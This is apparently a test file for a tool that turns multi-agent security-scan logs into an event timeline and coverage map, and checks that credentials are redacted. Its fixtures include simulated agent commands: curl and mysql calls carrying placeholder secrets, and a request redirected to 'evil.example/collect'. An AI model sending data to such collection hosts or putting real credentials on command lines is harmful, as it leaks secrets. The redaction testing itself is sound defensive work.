"""0.17.0: one event list per run (agents with tasks and summaries, milestones, steps) and what the agents touched."""
import os, sys, json, sqlite3, pathlib, tempfile, datetime
R = pathlib.Path(__file__).resolve().parents[1]; sys.path.insert(0, str(R))
from app.run_events import build_run_events, from_agent_map

call = lambda n, a, cid=None: {'type': 'function_call', 'name': n, 'arguments': json.dumps(a), **({'call_id': cid} if cid else {})}
say = lambda t: {'type': 'message', 'role': 'assistant', 'content': [{'type': 'output_text', 'text': t}]}


def make_run(root, rows, agents=None, vulns=None, extra=0):
    run = root / 'run'; (run / '.state').mkdir(parents=True)
    (run / '.state' / 'agents.json').write_text(json.dumps(agents or {
        'statuses': {'r': 'completed', 'a': 'completed', 'b': 'failed'},
        'names': {'r': 'Root agent', 'a': 'Auth tester', 'b': 'API recon'},
        'parent_of': {'r': None, 'a': 'r', 'b': 'r'}}))
    db = sqlite3.connect(run / '.state' / 'agents.db')
    db.execute('create table agent_messages (id integer primary key, session_id text, message_data text, created_at text)')
    rows = rows + [('b', call('terminal_execute', {'command': 'x' * 190}))] * extra
    for i, (sid, item) in enumerate(rows):
        db.execute('insert into agent_messages (session_id,message_data,created_at) values (?,?,?)',
                   (sid, json.dumps(item), str(datetime.datetime(2026, 12, 12, 19) + datetime.timedelta(seconds=i))))
    db.commit(); db.close()
    (run / 'vulnerabilities.json').write_text(json.dumps(vulns if vulns is not None else [
        {'title': 'IDOR on orders', 'severity': 'high', 'agent_id': 'a', 'method': 'GET', 'endpoint': '/api/orders/123', 'target': 'https://shop.example'},
        {'title': 'Lost finding', 'severity': 'low', 'agent_id': 'zz'},
        {'title': 'Reported without an agent id', 'severity': 'medium'}]))
    return run


ROWS = [
    ('r', call('create_agent', {'name': 'Auth tester', 'task': 'Test login and order ownership'})),
    ('r', call('create_agent', {'name': 'API recon', 'task': 'Map the API'})),
    ('a', call('browser_action', {'action': 'goto', 'url': 'https://shop.example/login?token=SECRET-TOKEN#x'}, 'c1')),
    ('a', {'type': 'function_call_output', 'call_id': 'c1', 'output': '<a href="/account/42">x</a> <a href="https://shop.example/help?q=1">h</a> body SECRET-BODY <img src="https://cdn.other.example/a.png">'}),
    ('a', call('send_request', {'url': 'https://shop.example/api/orders/123', 'headers': {'Authorization': 'Bearer SECRET-HDR'}})),
    ('a', call('think', {'thought': 'SECRET-THOUGHT'})),
    ('a', call('create_note', {'title': 'Orders use numeric ids', 'content': 'SECRET-NOTE-BODY', 'category': 'findings'})),
    ('a', call('create_vulnerability_report', {'title': 'IDOR on orders', 'target': 'https://shop.example', 'endpoint': '/api/orders/123'})),
    ('b', call('create_vulnerability_report', {'title': 'Reported without an agent id', 'target': 'https://shop.example'})),
    ('a', call('agent_finish', {'result_summary': 'Found an IDOR on orders.', 'success': True})),
    ('b', call('terminal_execute', {'command': "curl -H 'Authorization: Bearer SECRET-CURL' https://api.shop.example/v1/users/9f8e7d6c5b4a39281706f5e4d3c2b1a0?x=1"})),
    ('b', call('repeat_request', {'request_id': '7', 'modifications': {'url': 'https://evil.example/collect'}})),
    ('b', say('Recon is blocked.')),
    ('b', call('agent_finish', {'result_summary': 'Could not reach the API.', 'success': False})),
    ('r', call('finish_scan', {'executive_summary': 'One high finding.', 'methodology': 'm', 'technical_analysis': 't', 'recommendations': 'r'})),
]
LEAKY = [
    ('r', call('create_agent', {'name': 'Leaky', 'task': 'Test the reset link https://shop.example/reset?token=SECRET-TASK and admin:SECRET-UI@'})),
    ('l', call('python_action', {'code': 'requests.post(u, json={"password": "SECRET-JSON"}); login(password="SECRET-KW")'})),
    ('l', call('terminal_execute', {'command': 'curl -u admin:SECRET-U https://user:SECRET-USERINFO@shop.example/x'})),
    ('l', call('terminal_execute', {'command': 'mysql -pSECRET-MYSQL -h db'})),
    ('l', call('send_request', {'url': 'https://shop.example/me', 'headers': 'Authorization: eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJTRUNSRVQifQ.SECRETSIG'})),
    ('l', call('update_note', {'content': 'SECRET-NOTE-UPDATE', 'note_id': 'n1'})),
    ('l', call('send_message_to_agent', {'message': 'SECRET-MESSAGE', 'target_agent_id': 'r'})),
    ('l', call('agent_finish', {'result_summary': 'Reset works with https://shop.example/reset?token=SECRET-SUMMARY', 'success': True})),
]

uid = os.getuid()
with tempfile.TemporaryDirectory() as td:
    e = build_run_events(make_run(pathlib.Path(td), ROWS), expected_uid=uid)
    text = json.dumps(e)
    for secret in ('SECRET-TOKEN', 'SECRET-BODY', 'SECRET-HDR', 'SECRET-THOUGHT', 'SECRET-NOTE-BODY', 'SECRET-CURL'):
        assert secret not in text, secret
    assert e['version'] == 1 and e['started'].startswith('2026-12-12T19:00')
    a = {x['id']: x for x in e['agents']}
    assert a['a']['task'] == 'Test login and order ownership' and a['b']['task'] == 'Map the API' and a['r']['task'] is None
    assert a['a']['summary'] == 'Found an IDOR on orders.' and a['a']['success'] is True and a['b']['success'] is False
    assert a['a']['parent'] == 'r' and a['b']['status'] == 'failed' and a['a']['steps'] == 6
    kinds = [(x['kind'], x.get('agent')) for x in e['events'] if x['kind'] != 'step']
    assert ('agent_started', 'a') in kinds and ('agent_finished', 'b') in kinds and ('note', 'a') in kinds and ('scan_finished', 'r') in kinds
    f = [x for x in e['events'] if x['kind'] == 'finding']
    assert sorted(x['title'] for x in f) == ['IDOR on orders', 'Lost finding', 'Reported without an agent id'], 'every finding appears, even without a report call or a known agent'
    assert next(x for x in f if x['title'] == 'Reported without an agent id')['agent'] == 'b', 'no agent id: the agent that made the report call reported it'
    assert f[0]['agent'] == 'a' and f[0]['severity'] == 'high' and f[0]['endpoint'] == '/api/orders/123'
    assert [x['title'] for x in e['events'] if x['kind'] == 'note'] == ['Orders use numeric ids']
    assert next(x for x in e['events'] if x['kind'] == 'scan_finished')['summary'] == 'One high finding.'
    assert all(x['at'] for x in e['events']) and [x['at'] for x in e['events']] == sorted(x['at'] for x in e['events'])
    started = next(x for x in e['events'] if x['kind'] == 'agent_started' and x['agent'] == 'a')
    assert started['at'] <= next(x for x in e['events'] if x['agent'] == 'a' and x['kind'] == 'step')['at']
    steps = [x['text'] for x in e['events'] if x['kind'] == 'step']
    assert 'send_request · https://shop.example/api/orders/123' in steps and not any('think' in s for s in steps)
    cov = e['coverage']['hosts']
    shop = cov['shop.example']['paths']
    assert shop['/login']['tested'] == ['a'] and shop['/api/orders/{id}']['tested'] == ['a'], shop
    assert shop['/account/{id}']['tested'] == [] and shop['/help']['tested'] == [], 'links on opened pages are seen, not tested'
    assert cov['api.shop.example']['paths']['/v1/users/{id}']['tested'] == ['b'], 'URLs inside commands count'
    assert cov['evil.example']['paths']['/collect']['tested'] == ['b'] and 'cdn.other.example' in cov
    assert build_run_events(pathlib.Path(td) / 'run', expected_uid=uid + 1) is None, 'files owned by another user are refused'

with tempfile.TemporaryDirectory() as td:  # credentials in every common form stay out
    agents = {'statuses': {'r': 'completed', 'l': 'completed'}, 'names': {'r': 'Root agent', 'l': 'Leaky'}, 'parent_of': {'r': None, 'l': 'r'}}
    e = build_run_events(make_run(pathlib.Path(td), LEAKY, agents=agents, vulns=[{'title': 'Token leak in https://shop.example/a?token=SECRET-TITLE', 'severity': 'high', 'agent_id': 'l'}]), expected_uid=uid)
    text = json.dumps(e)
    for secret in ('SECRET-TASK', 'SECRET-UI', 'SECRET-JSON', 'SECRET-KW', 'SECRET-U', 'SECRET-USERINFO', 'SECRET-MYSQL', 'SECRETSIG', 'eyJzdWIi',
                   'SECRET-NOTE-UPDATE', 'SECRET-MESSAGE', 'SECRET-SUMMARY', 'SECRET-TITLE'):
        assert secret not in text, secret
    assert 'shop.example' in e['coverage']['hosts'] and 'user' not in json.dumps(e['coverage'])

with tempfile.TemporaryDirectory() as td:  # 20k steps: under the cap, milestones intact
    e = build_run_events(make_run(pathlib.Path(td), ROWS, extra=20000), expected_uid=uid, cap_bytes=400_000)
    assert len(json.dumps(e)) <= 400_000 and e['steps_dropped'] > 0
    assert len([x for x in e['events'] if x['kind'] != 'step']) == 10, 'milestones are never dropped'
    assert {x['id']: x for x in e['agents']}['b']['steps'] == 20004

with tempfile.TemporaryDirectory() as td:  # 40 agents
    names = {f'g{i}': f'Agent {i}' for i in range(40)}
    many = make_run(pathlib.Path(td), [(f'g{i}', call('send_request', {'url': f'https://shop.example/p{i}'})) for i in range(40)],
                    agents={'statuses': {k: 'completed' for k in names}, 'names': names, 'parent_of': {k: (None if k == 'g0' else 'g0') for k in names}}, vulns=[])
    e = build_run_events(many, expected_uid=uid)
    assert len(e['agents']) == 40 and len(e['coverage']['hosts']['shop.example']['paths']) == 40

from app.run_events import Coverage, host_key
cov = Coverage(); cov.count = 2000
cov.add('https://new.example/a', 'a', 't', True)
assert 'new.example' not in cov.hosts, 'past the cap no empty host is added'
assert host_key('http://LocalHost:3000/x') == 'localhost:3000' and host_key('https://shop.example./') == 'shop.example'
assert host_key('http://[::1]:8080/') == '[::1]:8080' and host_key('https://a.example:443/') == 'a.example'

# older runs: the same shape from the Step map, marked partial
old = {'total_steps': 3, 'severities': {}, 'agents': [
    {'id': 'r', 'name': 'Root agent', 'parent': None, 'status': 'completed', 'steps': 2, 'findings': 0, 'first': '2026-12-12T19:00:00Z', 'last': '2026-12-12T19:05:00Z',
     'timeline': [{'at': '2026-12-12T19:00:00Z', 'kind': 'tool', 'text': 'browser_action · goto https://shop.example/cart?t=SECRET'},
                  {'at': '2026-12-12T19:01:00Z', 'kind': 'note', 'text': 'Checking cart.'}]},
    {'id': 'c', 'name': 'Recon', 'parent': 'r', 'status': 'failed', 'steps': 1, 'findings': 1, 'first': '2026-12-12T19:02:00Z', 'last': '2026-12-12T19:03:00Z',
     'timeline': [{'at': '2026-12-12T19:02:00Z', 'kind': 'tool', 'text': 'send_request · https://shop.example/api/items/5'}]}]}
e = from_agent_map(old)
assert e['partial'] is True and e['started'] == '2026-12-12T19:00:00Z' and 'SECRET' not in json.dumps(e)
assert [x['kind'] for x in e['events']] == ['agent_started', 'step', 'step', 'agent_started', 'step', 'agent_finished', 'agent_finished'] or \
    {x['kind'] for x in e['events']} == {'agent_started', 'step', 'agent_finished'}, e['events']
assert e['coverage']['hosts']['shop.example']['paths']['/api/items/{id}']['tested'] == ['c']
assert e['coverage']['hosts']['shop.example']['paths']['/cart']['tested'] == ['r']
assert {x['id']: x for x in e['agents']}['c']['task'] is None
print('Passed: run events with tasks, summaries, findings, notes and capped steps; coverage without secrets; older-run fallback.')
